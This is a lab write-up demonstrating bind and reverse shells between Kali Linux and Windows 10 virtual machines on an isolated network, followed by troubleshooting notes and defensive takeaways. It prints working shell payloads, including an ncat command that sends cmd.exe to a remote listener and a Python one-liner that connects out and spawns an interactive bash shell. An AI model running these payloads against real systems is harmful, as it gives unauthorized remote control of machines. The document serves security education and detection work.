# Bind & Reverse Shell Lab (Windows 10 & Kali Linux)

> **Disclaimer:** This project was conducted strictly for educational purposes inside an isolated local virtual network (VirtualBox NAT Network). Do not use these techniques on systems without explicit authorization.

## Objective
To demonstrate the mechanics of **bind shells** and **reverse shells** across Windows and Linux environments, analyze how firewalls handle inbound vs. outbound traffic, and troubleshoot cross-platform shell compatibility issues.

## Lab Environment
* **Virtualization:** Oracle VM VirtualBox (Isolated NAT Network)
* **Linux Host (Kali Linux):** `10.0.2.15`
* **Windows Host (Windows 10):** `10.0.2.4`
* **Tools Used:** Ncat (Nmap), Netcat (`nc`), Python 3 (`socket`, `subprocess`, `os`)

---

## Lab Walkthrough

### 1. Reverse Shell: Windows 10 Target ➜ Kali Linux Attacker
* **Setup:** Configured Windows Defender Firewall rules and used `ncat.exe` to execute `cmd.exe` back to the attacker's IP.
* **Kali Listener:**
  ```bash
  nc -lvp 8080
  ```
* **Windows Payload:**
  ```cmd
  "C:\Program Files (x86)\Nmap\ncat.exe" 10.0.2.15 8080 -e cmd.exe
  ```

### 2. Reverse Shell: Kali Linux Target ➜ Windows 10 Attacker
* **Windows Listener:**
  ```cmd
  ncat -lvp 8080
  ```
* **Kali Python Payload:**
  ```bash
  python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.2.4",8080));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"])'
  ```

### 3. Bind Shell: Windows 10 Target ⬅ Kali Linux Attacker
* **Windows Listener (Bound to port 8080):**
  ```cmd
  "C:\Program Files (x86)\Nmap\ncat.exe" -lvp 8080 -e cmd.exe
  ```
* **Kali Connection:**
  ```bash
  ncat 10.0.2.4 8080
  ```

### 4. Bind Shell: Kali Linux Target ⬅ Windows 10 Attacker
* **Kali Python Listener (Bound to port 4444):**
  ```bash
  python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind(("0.0.0.0",4444));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);p=subprocess.call(["/bin/bash","-i"])'
  ```
* **Windows PowerShell Connection:**
  ```powershell
  ncat 10.0.2.15 4444
  ```

---

## Key Challenges & Troubleshooting
1. **Windows Netcat (`nc`) Limitations:** Standard `nc.exe` builds often lack the `-e` execution flag or trigger immediate Defender blocks. Resolved by using `ncat.exe` via Nmap and specifying the full executable path.
2. **Kali Shell Compatibility (`/dev/tcp`):** Kali's default `zsh` shell does not natively support Bash's `/dev/tcp` redirection. Resolved by writing a Python 3 socket script to redirect `stdin`, `stdout`, and `stderr` to `/bin/bash`.
3. **Carriage Return (`\r`) Parsing Errors:** Connecting from Windows PowerShell/CMD to a basic Linux `nc` listener caused `command not found` errors due to Windows CRLF (`\r\n`) line endings. Using a Python socket listener cleanly handled the interactive `/bin/bash` session.

## Defensive Takeaways (Blue Team Perspective)
* **Egress Filtering:** Reverse shells succeed because firewalls typically allow outbound traffic on common ports (like `8080` or `443`). Strict outbound firewall rules limit unauthorized C2 callbacks.
* **Endpoint Detection:** Monitoring process creation chains (e.g., `ncat.exe` or `python3` spawning `cmd.exe` or `/bin/bash`) and inspecting active network sockets (`netstat -ano` or `ss -antp`) helps detect active shell sessions.
